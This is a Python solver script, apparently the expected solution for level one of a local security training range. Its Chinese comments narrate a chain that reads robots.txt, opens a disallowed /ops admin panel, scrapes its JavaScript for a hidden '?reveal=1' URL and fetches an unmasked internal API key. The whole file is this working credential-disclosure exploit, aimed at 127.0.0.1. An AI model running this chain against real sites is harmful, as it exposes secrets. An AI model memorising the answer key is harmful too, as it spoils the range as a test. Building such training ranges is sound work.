"""l01 预期解法：robots → 面板 → 读 ops.js 拿参数 → 展开凭据。"""
from __future__ import annotations

import json
import re
import urllib.error
import urllib.request


def _get(url: str, timeout: float = 10.0):
    req = urllib.request.Request(url, headers={"User-Agent": "range-selftest/1.0"})
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def solve(level, ctx, svcs):
    port = next(s["port"] for s in svcs if s["name"] == "web")
    base = f"http://127.0.0.1:{port}"

    # 1) robots.txt
    status, txt = _get(f"{base}/robots.txt")
    if status != 200:
        raise RuntimeError("robots.txt 不可读")
    disallow = [ln.split(":", 1)[1].strip() for ln in txt.splitlines()
                if ln.lower().startswith("disallow:")]
    ops = next((p for p in disallow if p.startswith("/ops")), "")
    if not ops:
        raise RuntimeError(f"robots.txt 里没有运维目录：{disallow}")

    # 2) robots 里被 disallow 的运维路径本身就是入口
    panel = ops if ops.endswith("/") else ops + "/"
    status, page = _get(f"{base}{panel}")
    if status != 200:
        raise RuntimeError(f"面板不可用 {status}")

    # 3) 面板页面引用了一个前端脚本；脚本里有展开凭据的参数
    js_paths = re.findall(r'src="(/static/[^"]+\.js)"', page)
    reveal_url = ""
    for js in js_paths:
        st2, code = _get(f"{base}{js}")
        m = re.search(r"'(/[^']*\?reveal=1)'", code)
        if m:
            reveal_url = m.group(1)
            break
    if not reveal_url:
        raise RuntimeError(f"前端脚本里没找到展开参数（{js_paths}）")

    # 4) 带参数请求 → 完整凭据
    status, body = _get(f"{base}{reveal_url}")
    if status != 200:
        raise RuntimeError(f"展开失败 {status}")
    data = json.loads(body)
    key = (data.get("credentials") or {}).get("internal_api_key", "")
    if not key or "*" in key:
        raise RuntimeError(f"凭据仍是打码值：{key}")
    return key
